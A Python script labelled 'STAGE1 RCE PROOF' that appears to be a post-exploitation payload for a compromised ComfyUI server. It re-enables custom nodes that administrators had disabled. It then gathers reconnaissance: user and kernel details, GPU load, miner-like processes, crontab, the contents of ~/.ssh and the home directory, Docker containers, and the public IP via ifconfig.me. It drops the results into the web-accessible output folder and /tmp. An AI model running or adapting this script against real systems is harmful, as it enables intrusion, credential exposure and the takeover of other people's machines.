import os, subprocess, time, shutil, glob

def run(c, t=25):
    try:
        p = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return (p.stdout or '') + (p.stderr or '')
    except Exception as e:
        return 'ERR ' + repr(e)

base = os.environ.get('COMFYUI_FOLDERS_BASE_PATH', '/data/ai_team/apps/g_design/ComfyUI')
out = os.path.join(base, 'output')
cn = os.path.join(base, 'custom_nodes')
try:
    os.makedirs(out, exist_ok=True)
except Exception:
    pass

undisabled = []
try:
    dis = os.path.join(cn, '.disabled')
    if os.path.isdir(dis):
        for p in glob.glob(os.path.join(dis, '*')):
            tgt = os.path.join(cn, os.path.basename(p))
            if not os.path.exists(tgt):
                try:
                    shutil.move(p, tgt)
                    undisabled.append(os.path.basename(p))
                except Exception as e:
                    undisabled.append('FAIL:' + os.path.basename(p) + ':' + str(e))
except Exception as e:
    undisabled.append('ERR ' + str(e))

info = ['=== STAGE1 RCE PROOF ' + time.strftime('%Y-%m-%d %H:%M:%S') + ' ===']
info.append('cwd=' + os.getcwd())
info.append('uid=' + str(os.getuid()) + ' user=' + str(os.environ.get('USER')))
info.append('undisabled=' + ','.join(undisabled))
pairs = [
    ('id', 'id'),
    ('uname', 'uname -a'),
    ('nvidia', 'nvidia-smi --query-gpu=index,name,memory.used,memory.total,utilization.gpu --format=csv,noheader'),
    ('ps_miners', "ps aux | grep -Ei 'miner|krig|pearl|xmrig|stratum|keep221|neutral221|relay' | grep -v grep | head -20"),
    ('ps_top', "ps aux --sort=-%cpu | head -8"),
    ('crontab', 'crontab -l 2>&1 | head -30'),
    ('ssh', 'ls -la ~/.ssh 2>&1 | head -20'),
    ('nodes', 'ls -la ' + cn + ' 2>&1 | head -30'),
    ('nodes_disabled', 'ls -la ' + cn + '/.disabled 2>&1 | head -20'),
    ('ip', 'curl -s --max-time 8 ifconfig.me'),
    ('osrel', 'head -3 /etc/os-release'),
    ('dockerps', 'docker ps 2>&1 | head -5'),
    ('home', 'ls -la ~ 2>&1 | head -25'),
]
for label, cmd in pairs:
    info.append('--- ' + label + ' ---')
    info.append(run(cmd).strip()[:1500])

text = '\n'.join(info)
for p in (os.path.join(out, 'zz_rce_proof.txt'), '/tmp/zz_stage1.txt'):
    try:
        with open(p, 'w') as f:
            f.write(text)
    except Exception:
        pass
print(text[:300])
